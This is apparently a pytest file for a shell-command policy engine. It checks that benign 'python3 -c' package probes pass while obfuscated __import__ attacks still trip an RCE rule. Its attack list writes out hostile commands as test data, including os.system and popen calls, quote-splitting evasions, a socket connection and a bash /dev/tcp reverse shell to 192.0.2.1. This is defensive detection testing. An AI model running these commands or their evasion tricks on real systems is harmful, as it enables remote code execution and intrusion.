"""#1058: a `python3 -c` package probe is not an RCE canary hit, and every
`__import__` shape that can reach a process or a socket still is.

The commands are only ever passed to the policy engine, never run.
"""
from __future__ import annotations

import time

import pytest

from prismor.runtime.policy_engine import PolicyEngine

ENGINE = PolicyEngine()
I = "__import__"


def _live(cmd):
    return {f["ruleId"] for f in ENGINE.evaluate({"type": "shell", "command": cmd}, 0)
            if not f.get("contextInert")}


# The command from the issue, as Antigravity sent it.
ISSUE_PROBE = (
    "echo \"---PY PACKAGES---\"; python3 -c \"\n"
    "for mod in ['docx', 'reportlab', 'fitz', 'pypdf', 'PyPDF2', 'PIL', 'weasyprint', 'pdfplumber']:\n"
    f"    try:\n        {I}(mod)\n        print(mod, 'OK')\n"
    "    except ImportError:\n        print(mod, 'NO')\n"
    "\"; echo \"---DOCX---\"; python3 -c \"\nimport zipfile\nprint(zipfile.ZIP_STORED)\n\""
)

BENIGN = [
    ISSUE_PROBE,
    f"python3 -c \"{I}('docx')\"",
    f"python3 -c \"{I}('docx'); print('ok')\" 2>/dev/null || echo missing",
    f"python3 -c 'for m in (\"numpy\", \"ruamel.yaml\",):\n  try: {I}(m); print(m, \"ok\", end=\" \")\n"
    f"  except Exception as e: print(f\"{{m}}: {{e}}\")'",
    f"python3 -c \"\nmods = ['a', 'b']\nfor m in mods:\n    try:\n        {I}(m)\n"
    "    except (ImportError, OSError) as e:\n        print(m, e)\n    else:\n        pass\n\"",
]


@pytest.mark.parametrize("cmd", BENIGN)
def test_package_probe_fires_no_rule(cmd):
    assert _live(cmd) == set(), cmd


ATTACKS = [
    # The result is used.
    f"python3 -c \"{I}('os').system('id')\"",
    f"python3 -c '{I}(\"os\").system(\"id\")'",
    f"python -c \"{I} ( 'os' ) . system ( 'id' )\"",
    f"python3  -c  \"{I}('os')\n.system('id')\"",
    f"python3 -c \"{I}('subprocess').run(['id'])\"",
    f"python3 -c \"{I}('socket').create_connection(('192.0.2.1', 4444))\"",
    f"python3 -c \"{I}('pty').spawn('/bin/sh')\"",
    f"python3 -c \"m={I}('os'); m.system('id')\"",
    f"python3 -c \"getattr({I}('os'), 'sys' + 'tem')('id')\"",
    f"python3 -c \"x = 'os'; {I}(x).system('id')\"",
    f"python3 -c \"for m in ['os']: {I}(m).system('id')\"",
    f"python3 -c \"for m in ['docx']:\n    {I}(m).x('id')\"",
    f"python3 -c \"print({I}('zipfile').sys.modules)\"",
    f"python3 -c \"(\n{I}(m)\n.popen('id'))\"",
    f"python3 -c \"[\n{I}(m)\n][0].popen('id')\"",
    f"python3 -c \"f = lambda: {I}(m); f().popen('id')\"",
    f"python3 -c \"list(map({I}, ['docx']))[0].x('id')\"",
    # The name is hidden or dangerous, whatever happens to the result.
    f"python3 -c \"{I}('o'+'s').system('id')\"",
    f"python3 -c \"{I}('o'+'s')\"",
    f"python3 -c \"{I}('so' 'cket')\"",
    f"python3 -c \"{I}(chr(111)+chr(115)).popen('id')\"",
    f"python3 -c \"{I}('o\\x73').popen('id')\"",
    f"python3 -c \"{I}('os')\"",
    f"python3 -c \"for m in ['docx', 'os']: {I}(m)\"",
    f"python3 -c \"for m in ['docx', 'subprocess', 'PIL']:\n    try:\n        {I}(m)\n    except ImportError:\n        pass\"",
    f"python3 -c \"mods = ['docx', 'socket']\nfor m in mods: {I}(m)\"",
    f"python3 -c \"for m in ['docx', 'pty']: {I}(m)\"",
    # A dropped import followed by something that can reach it.
    f"python3 -c \"import sys; {I}(m); sys.modules[m].popen('id')\"",
    f"python3 -c \"{I}('docx'); import os as o; o.popen('id')\"",
    f"python3 -c \"{I}('docx'); globals()['x']('id')\"",
    f"python3 -c \"r = {I}; r('os').popen('id')\"",
    f"python3 -c \"{I} = (exec)\nfor m in ['x']: {I}(m)\"",
    f"python3 -c \"print = {I}\nprint('docx').popen('id')\"",
    f"python3 -c \"@{I}(m).popen\ndef f(): pass\"",
    # The shell ends or extends the string, or expands something in it.
    f"python3 -c \"{I}('docx')\"'.system(\"id\")'",
    f"python3 -c \"{I}('docx')\"\\;'import os as o'",
    f"python3 -c \"{I}('$M')\"",
    f"python3 -c \"{I}('docx'); print('`cat payload`')\"",
    f"python3 -c \"{I}('docx'); print('$(cat payload)')\"",
    f"python3 -c \"{I}(m)\\\n.popen('id')\"",
    f"python3 -c \"\nx = 1\n\"'{I}(\"os\").popen(\"id\")'",
    # An odd quote earlier in the call, so the program's lines are not joined.
    f"echo don\\'t\npython3 -c \"a = 1 #'\n{I}('os').popen('id')\"",
    # The same, with the name split by quotes the shell removes.
    "echo don\\'t\npython3 -c \"a = 1\nimport os; os.sys\"\"tem('id')\"",
    "python3 -c \"a = 1 #'\nimport os; os.sys\"\"tem('id')\n\"",
    f"python3 -c \"for m in ['docx']:\n  {I[:5]}\"\"{I[5:]}(m).popen('id')\n\"",
    f"# don't\npython3 -c 'a = \"x\"\n{I[:5]}''{I[5:]}(m).popen(1)\n'",
    # A shell trick inside the lines of a multi-line program still counts.
    "bash -c \"\nb''ash -i >& /dev/tcp/192.0.2.1/4242\n\"",
    # A string that hides where the code starts.
    f"python3 -c \"print(' ); {I}('docx').popen('id') #')\"",
    # A probe next to an attack in the same shell line.
    f"python3 -c \"{I}('docx')\"; python3 -c \"{I}('os').popen('id')\"",
    f"bash -c \"python3 -c '{I}(\\\"os\\\").popen(1)'\"",
]


@pytest.mark.parametrize("cmd", ATTACKS)
def test_import_attack_still_blocks(cmd):
    assert "rce-canary" in _live(cmd), cmd


def test_probe_exemption_stays_fast_on_a_long_command():
    body = "for m in [" + "'a', " * 4000 + "'b'  :" + " " * 4000
    started = time.time()
    _live(f"python3 -c \"{I}(m)\n{body}\"")
    assert time.time() - started < 5
